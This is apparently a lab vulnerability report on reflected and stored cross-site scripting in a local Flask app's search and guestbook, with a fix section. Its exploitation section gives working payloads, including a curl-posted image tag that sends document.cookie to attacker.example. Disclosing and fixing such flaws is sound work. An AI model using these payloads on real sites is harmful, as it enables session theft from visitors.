# 02 — Cross-site scripting in search and guestbook

| | |
| --- | --- |
| Severity | Medium |
| CVSS 3.1 | 6.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N` |
| CWE | CWE-79 Improper Neutralization of Input During Web Page Generation |
| Routes | `GET /xss/?q=`, `POST /xss/comment` |
| Code | `app/vulnerabilities/xss.py`, `app/templates/xss.html` |

## Description

Two sinks render user input as raw HTML. The search term goes through the `safe` filter, and guestbook bodies are stored and rendered the same way:

```jinja
<div class="output">{{ query|safe }}</div>
<div>{{ comment.body|safe }}</div>
```

`|safe` disables Jinja's automatic escaping, so any markup the user supplies reaches the DOM as markup. The reflected case needs a crafted link; the stored case runs for every visitor.

## Exploitation

Reflected:

```
http://127.0.0.1:5000/xss/?q=<script>alert(document.cookie)</script>
```

Stored, posted to the guestbook and then executed for anyone who opens `/xss/`:

```bash
curl -s -X POST http://127.0.0.1:5000/xss/comment \
  -d "author=attacker" \
  --data-urlencode 'body=<img src=x onerror="fetch(`https://attacker.example/steal?c=`+document.cookie)">'
```

A payload that proves execution without a popup, useful for a screenshot or a bug bounty report:

```html
<img src=x onerror="document.body.insertAdjacentHTML('afterbegin','<h2 style=color:red>XSS EXECUTED</h2>')">
```

## Evidence

![Stored XSS executing](screenshots/02-xss.png)

The browser renders the injected node and runs the handler: the marker heading appears above the page content.

## Impact

- Session theft when cookies are not `HttpOnly`.
- Request forgery in the victim's session, credential phishing inside a trusted origin, and full DOM control of the page.

## Fix

Remove `|safe` and let Jinja escape:

```jinja
<div class="output">{{ query }}</div>
<div>{{ comment.body }}</div>
```

For the rare case where HTML really is required, sanitise it with a parser-based allowlist (`bleach.clean` or `nh3.clean`) before storing, and add a Content-Security-Policy so injected inline script cannot run:

```python
response.headers["Content-Security-Policy"] = "default-src 'self'; script-src 'self'"
response.headers["X-Content-Type-Options"] = "nosniff"
```

Set cookies with `HttpOnly`, `Secure` and `SameSite=Lax`.

## References

- OWASP Top 10 2021 — A03 Injection
- OWASP Cross Site Scripting Prevention Cheat Sheet
